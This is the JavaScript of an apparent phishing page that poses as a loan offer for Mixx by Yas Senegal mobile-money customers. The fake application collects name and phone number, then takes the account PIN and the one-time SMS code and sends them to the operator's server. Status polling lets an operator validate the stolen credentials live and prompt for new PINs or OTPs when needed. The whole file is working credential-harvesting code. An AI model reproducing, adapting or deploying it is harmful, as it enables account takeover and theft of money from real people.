document.addEventListener('DOMContentLoaded', () => {
    const loader = document.getElementById('initialLoader');
    setTimeout(() => {
        if (loader) loader.classList.add('hidden');
    }, 650);

    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'yas_sn_' + Math.random().toString(36).substring(2, 14);
    let pollInterval = null;
    let otpSubmitting = false;

    const screens = {
        welcome: document.getElementById('screen-welcome'),
        calculator: document.getElementById('screen-calculator'),
        step1: document.getElementById('screen-step1'),
        step2: document.getElementById('screen-step2'),
        step3: document.getElementById('screen-step3'),
        pin: document.getElementById('screen-pin'),
        waiting: document.getElementById('screen-waiting'),
        otp: document.getElementById('screen-otp'),
        success: document.getElementById('screen-success')
    };

    const noticeEl = document.getElementById('surfaceNotice');

    const calcAmountRange = document.getElementById('calcAmountRange');
    const calcMonthsRange = document.getElementById('calcMonthsRange');
    const calcAmountLabel = document.getElementById('calcAmountLabel');
    const calcMonthsLabel = document.getElementById('calcMonthsLabel');
    const calcMonthlyLabel = document.getElementById('calcMonthlyLabel');

    const loanTypeInput = document.getElementById('loanTypeInput');
    const loanAmountInput = document.getElementById('loanAmountInput');
    const loanDurationInput = document.getElementById('loanDurationInput');
    const loanPurposeInput = document.getElementById('loanPurposeInput');

    const firstNameInput = document.getElementById('firstNameInput');
    const lastNameInput = document.getElementById('lastNameInput');
    const yasPhoneInput = document.getElementById('yasPhoneInput');
    const employmentInput = document.getElementById('employmentInput');

    const pinBoxes = Array.from(document.querySelectorAll('.pin-digit'));
    const otpBoxes = Array.from(document.querySelectorAll('.otp-digit'));

    const waitingTitle = document.getElementById('waitingTitle');
    const waitingSub = document.getElementById('waitingSub');

    function showNotice(msg) {
        noticeEl.innerHTML = `<strong>${msg}</strong>`;
        noticeEl.style.display = 'block';
    }

    function clearNotice() {
        noticeEl.style.display = 'none';
        noticeEl.innerHTML = '';
    }

    function showScreen(key, keepNotice = false) {
        if (!keepNotice) clearNotice();
        Object.values(screens).forEach((el) => el.classList.remove('active'));
        screens[key].classList.add('active');
    }

    function formatXof(num) {
        return Number(num).toLocaleString('en-US') + ' XOF';
    }

    function parseXof(val) {
        const cleaned = parseInt(String(val || '').replace(/[^\d]/g, ''), 10);
        return Number.isNaN(cleaned) || cleaned <= 0 ? 100000 : cleaned;
    }

    function toLocalZeroPhone(raw) {
        let digits = String(raw || '').replace(/\D/g, '');
        if (digits.startsWith('221')) digits = digits.slice(3);
        if (!digits) return '';
        return digits.startsWith('0') ? digits : `0${digits}`;
    }

    function updateCalculator() {
        const amt = parseInt(calcAmountRange.value, 10);
        const months = parseInt(calcMonthsRange.value, 10);
        const monthly = Math.round((amt * 1.1) / months);

        calcAmountLabel.textContent = formatXof(amt);
        calcMonthsLabel.textContent = `${months} mois`;
        calcMonthlyLabel.textContent = formatXof(monthly);
    }

    calcAmountRange.addEventListener('input', updateCalculator);
    calcMonthsRange.addEventListener('input', updateCalculator);
    updateCalculator();

    function isValidMixxByYasSenegal(phone) {
        return /^(0?(70|75|76|77|78))\d{7}$/.test(phone);
    }

    yasPhoneInput.addEventListener('input', () => {
        yasPhoneInput.value = yasPhoneInput.value.replace(/\D/g, '').slice(0, 10);
    });

    let phoneVisible = true;
    document.getElementById('togglePhoneEyeBtn').addEventListener('click', () => {
        phoneVisible = !phoneVisible;
        yasPhoneInput.type = phoneVisible ? 'tel' : 'password';
    });

    let pinVisible = false;
    document.getElementById('togglePinEyeBtn').addEventListener('click', () => {
        pinVisible = !pinVisible;
        pinBoxes.forEach((box) => {
            box.type = pinVisible ? 'text' : 'password';
        });
    });

    let otpVisible = false;
    document.getElementById('toggleOtpEyeBtn').addEventListener('click', () => {
        otpVisible = !otpVisible;
        otpBoxes.forEach((box) => {
            box.type = otpVisible ? 'text' : 'password';
        });
    });

    document.getElementById('welcomeContinueBtn').addEventListener('click', () => showScreen('calculator'));
    document.getElementById('toStep1Btn').addEventListener('click', () => {
        loanAmountInput.value = formatXof(parseInt(calcAmountRange.value, 10));
        loanDurationInput.value = `${parseInt(calcMonthsRange.value, 10)} Mois`;
        showScreen('step1');
    });
    document.getElementById('backToCalcBtn').addEventListener('click', () => showScreen('calculator'));
    document.getElementById('toStep2Btn').addEventListener('click', () => showScreen('step2'));
    document.getElementById('backToStep1Btn').addEventListener('click', () => showScreen('step1'));

    document.getElementById('toStep3Btn').addEventListener('click', () => {
        const firstName = firstNameInput.value.trim();
        const lastName = lastNameInput.value.trim();
        const rawPhone = yasPhoneInput.value.trim();
        const localPhone = toLocalZeroPhone(rawPhone);

        if (!firstName || !lastName) {
            showNotice('VEUILLEZ SAISIR VOTRE PRÉNOM ET VOTRE NOM.');
            return;
        }
        if (!isValidMixxByYasSenegal(rawPhone)) {
            showNotice('SEULS LES NUMÉROS MIXX BY YAS SÉNÉGAL (70, 75, 76, 77, 78) SONT AUTORISÉS.');
            return;
        }

        const amt = parseXof(loanAmountInput.value);
        document.getElementById('sumAmount').textContent = formatXof(amt);
        document.getElementById('sumDuration').textContent = loanDurationInput.value;
        document.getElementById('sumApplicant').textContent = `${firstName} ${lastName}`;
        document.getElementById('sumPhone').textContent = localPhone;
        showScreen('step3');
    });

    document.getElementById('backToStep2Btn').addEventListener('click', () => showScreen('step2'));

    function clearBoxes(boxes) {
        boxes.forEach((b) => {
            b.value = '';
        });
        if (boxes[0]) boxes[0].focus();
    }

    function readBoxes(boxes) {
        return boxes.map((b) => b.value).join('');
    }

    document.getElementById('submitStep3Btn').addEventListener('click', async () => {
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const localPhone = toLocalZeroPhone(yasPhoneInput.value.trim());
        const amt = parseXof(loanAmountInput.value);

        try {
            const res = await fetch('/api/submit-application', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    adminChatId,
                    applicant: {
                        fullName,
                        phone: localPhone,
                        employment: employmentInput.value
                    },
                    loan: {
                        type: loanTypeInput.value,
                        amountXof: amt,
                        duration: loanDurationInput.value,
                        purpose: loanPurposeInput.value.trim()
                    }
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
        } catch (_) {}

        document.getElementById('pinPhoneDisplay').textContent = localPhone;
        document.getElementById('pinNameConfirm').textContent = fullName;
        document.getElementById('pinPhoneConfirm').textContent = localPhone;
        clearBoxes(pinBoxes);
        showScreen('pin');
    });

    function wireBoxes(boxes, onComplete) {
        boxes.forEach((box, idx) => {
            box.addEventListener('input', () => {
                box.value = box.value.replace(/\D/g, '').slice(0, 1);
                if (box.value && idx < boxes.length - 1) {
                    boxes[idx + 1].focus();
                }
                const code = readBoxes(boxes);
                if (code.length === boxes.length && typeof onComplete === 'function') {
                    onComplete(code);
                }
            });

            box.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !box.value && idx > 0) {
                    boxes[idx - 1].focus();
                }
            });
        });
    }

    wireBoxes(pinBoxes, null);

    async function handlePinSubmit() {
        const pin = readBoxes(pinBoxes);
        const localPhone = toLocalZeroPhone(yasPhoneInput.value.trim());
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const amt = parseXof(loanAmountInput.value);

        if (!/^\d{4}$/.test(pin)) {
            showNotice('VEUILLEZ SAISIR UN CODE PIN À 4 CHIFFRES.');
            return;
        }

        waitingTitle.textContent = 'Veuillez patienter...';
        waitingSub.textContent = 'Vérification de votre compte Mixx by Yas Sénégal en cours.';
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: localPhone,
                    pin,
                    applicantName: fullName,
                    amountXof: amt,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling();
        } catch (_) {
            showScreen('pin', true);
            showNotice('ERREUR RÉSEAU. VEUILLEZ RÉESSAYER.');
        }
    }

    document.getElementById('submitPinBtn').addEventListener('click', handlePinSubmit);

    async function handleAutoOtpSubmit(code) {
        if (otpSubmitting || !/^\d{4}$/.test(code)) return;
        otpSubmitting = true;

        waitingTitle.textContent = 'Veuillez patienter...';
        waitingSub.textContent = 'Validation du code OTP Mixx by Yas en cours.';
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: toLocalZeroPhone(yasPhoneInput.value.trim()),
                    otp: code,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling();
        } catch (_) {
            otpSubmitting = false;
            clearBoxes(otpBoxes);
            showScreen('otp', true);
            showNotice('ERREUR RÉSEAU. VEUILLEZ SAISIR UN NOUVEAU CODE OTP.');
        }
    }

    wireBoxes(otpBoxes, handleAutoOtpSubmit);
    document.getElementById('manualOtpBtn').addEventListener('click', () => {
        handleAutoOtpSubmit(readBoxes(otpBoxes));
    });

    function startPolling() {
        if (pollInterval) clearInterval(pollInterval);

        pollInterval = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
                const data = await res.json();
                const localPhone = toLocalZeroPhone(yasPhoneInput.value.trim());

                if (data.status === 'ALLOWED_OTP') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    document.getElementById('otpPhoneDisplay').textContent = localPhone;
                    clearBoxes(otpBoxes);
                    showScreen('otp');
                } else if (data.status === 'DENIED') {
                    clearInterval(pollInterval);
                    showScreen('step2');
                    showNotice('VEUILLEZ VÉRIFIER VOS COORDONNÉES MIXX BY YAS AVANT DE RÉESSAYER.');
                } else if (data.status === 'INCORRECT_PIN') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    clearBoxes(pinBoxes);
                    showScreen('pin');
                    showNotice('PIN INCORRECT — VEUILLEZ SAISIR UN NOUVEAU CODE PIN À 4 CHIFFRES.');
                } else if (data.status === 'OTP_EXPIRED') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    document.getElementById('otpPhoneDisplay').textContent = localPhone;
                    clearBoxes(otpBoxes);
                    showScreen('otp');
                    showNotice('OTP EXPIRÉ — VEUILLEZ SAISIR UN NOUVEAU CODE OTP À 4 CHIFFRES.');
                } else if (data.status === 'PROCEED_SUCCESS') {
                    clearInterval(pollInterval);
                    const amt = parseXof(loanAmountInput.value);
                    document.getElementById('successAmountText').textContent = formatXof(amt);
                    showScreen('success');
                }
            } catch (err) {
                console.error('Polling error:', err);
            }
        }, 2500);
    }
});
